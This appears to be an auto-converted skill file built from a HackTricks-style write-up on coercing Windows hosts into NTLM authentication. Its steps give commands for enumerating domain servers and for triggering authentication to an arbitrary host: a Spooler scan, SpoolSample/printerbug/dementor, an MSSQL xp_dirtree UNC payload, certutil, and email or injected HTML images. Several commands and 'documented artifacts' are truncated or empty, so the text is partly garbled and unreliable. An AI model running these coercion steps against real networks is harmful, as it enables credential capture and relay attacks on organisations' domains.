---
id: challenge-force-ntlm-privileged-authentication-243529
name: Force NTLM Privileged Authentication
description: SharpSystemTriggers is a collection of remote authentication triggers coded in C# using MIDL compiler for avoiding 3rd party dependencies.
category: pwn
triggers: [force ntlm privileged authentication, general, unknown, force, ntlm, privileged, authentication]
tools: [python, file, responder]
artifacts: [.txt]
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: shishirsub10-hacktricks-bea1dce4e9fb
source_type: challenge
version: 1.0.0
level: technique
depends_on: [pwn-category-overview]
references: [skill:pwn-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Force NTLM Privileged Authentication

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `shishirsub10-hacktricks-bea1dce4e9fb.json` (`TECH-2324B9A173AB4D1C`)
**Source validation:** `imported`

## When to use

- Force NTLM Privileged Authentication
- general
- Unknown

## Steps

### 1. Finding Windows Servers on the domain

Using PowerShell, get a list of Windows boxes. Servers are usually priority, so lets focus there:

```bash
Get-ADComputer -Filter {(OperatingSystem -like "*windows*server*") -and (OperatingSystem -notlike "2016") -and (Enabled -eq "True")} -Properties * | select Name | ft -HideTableHeaders > servers.txt
```

### 2. Finding Spooler services listening

Using a slightly modified @mysmartlogin's (Vincent Le Toux's) SpoolerScanner, see if the Spooler Service is listening: You can also use rpcdump.py on Linux and look for the MS-RPRN Protocol

```bash
. .\Get-SpoolStatus.ps1
ForEach ($server in Get-Content servers.txt) {Get-SpoolStatus $server}
```

### 3. Finding Spooler services listening (command 2)

Using a slightly modified @mysmartlogin's (Vincent Le Toux's) SpoolerScanner, see if the Spooler Service is listening: You can also use rpcdump.py on Linux and look for the MS-RPRN Protocol

```bash
rpcdump.py DOMAIN/USER:PASSWORD@SERVER.DOMAIN.COM | grep MS-RPRN
```

### 4. Ask the service to authenticate against an arbitrary host

You can compile SpoolSample from here. or use 3xocyte's dementor.py or printerbug.py if you're on Linux

```bash
SpoolSample.exe
```

### 5. Ask the service to authenticate against an arbitrary host (command 2)

You can compile SpoolSample from here. or use 3xocyte's dementor.py or printerbug.py if you're on Linux

```bash
python dementor.py -d domain -u username -p password  
printerbug.py 'domain/username:password'@
```

### 6. MSSQL

Or use this other technique: https://github.com/p0dalirius/MSSQL-Analysis-Coerce Documented artifact: EXEC xp_dirtree '\\{target_ip}\pwn', 1, 1

### 7. Certutil

It's possible to use certutil.exe lolbin (Microsoft-signed binary) to coerce NTLM authentication:

```bash
certutil.exe -syncwithWU  \\127.0.0.1\share
```

### 8. Via email

If you know the email address of the user that logs inside a machine you want to compromise, you could just send him an email with a 1x1 image such as and when he opens it, he will try to authenticate. Documented artifact:

### 9. MitM

If you can perform a MitM attack to a computer and inject HTML in a page he will visualize you could try injecting an image like the following in the page: Documented artifact:

## Placeholders to review

`PASSWORD`, `SERVER`, `COM`, `RPRN`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
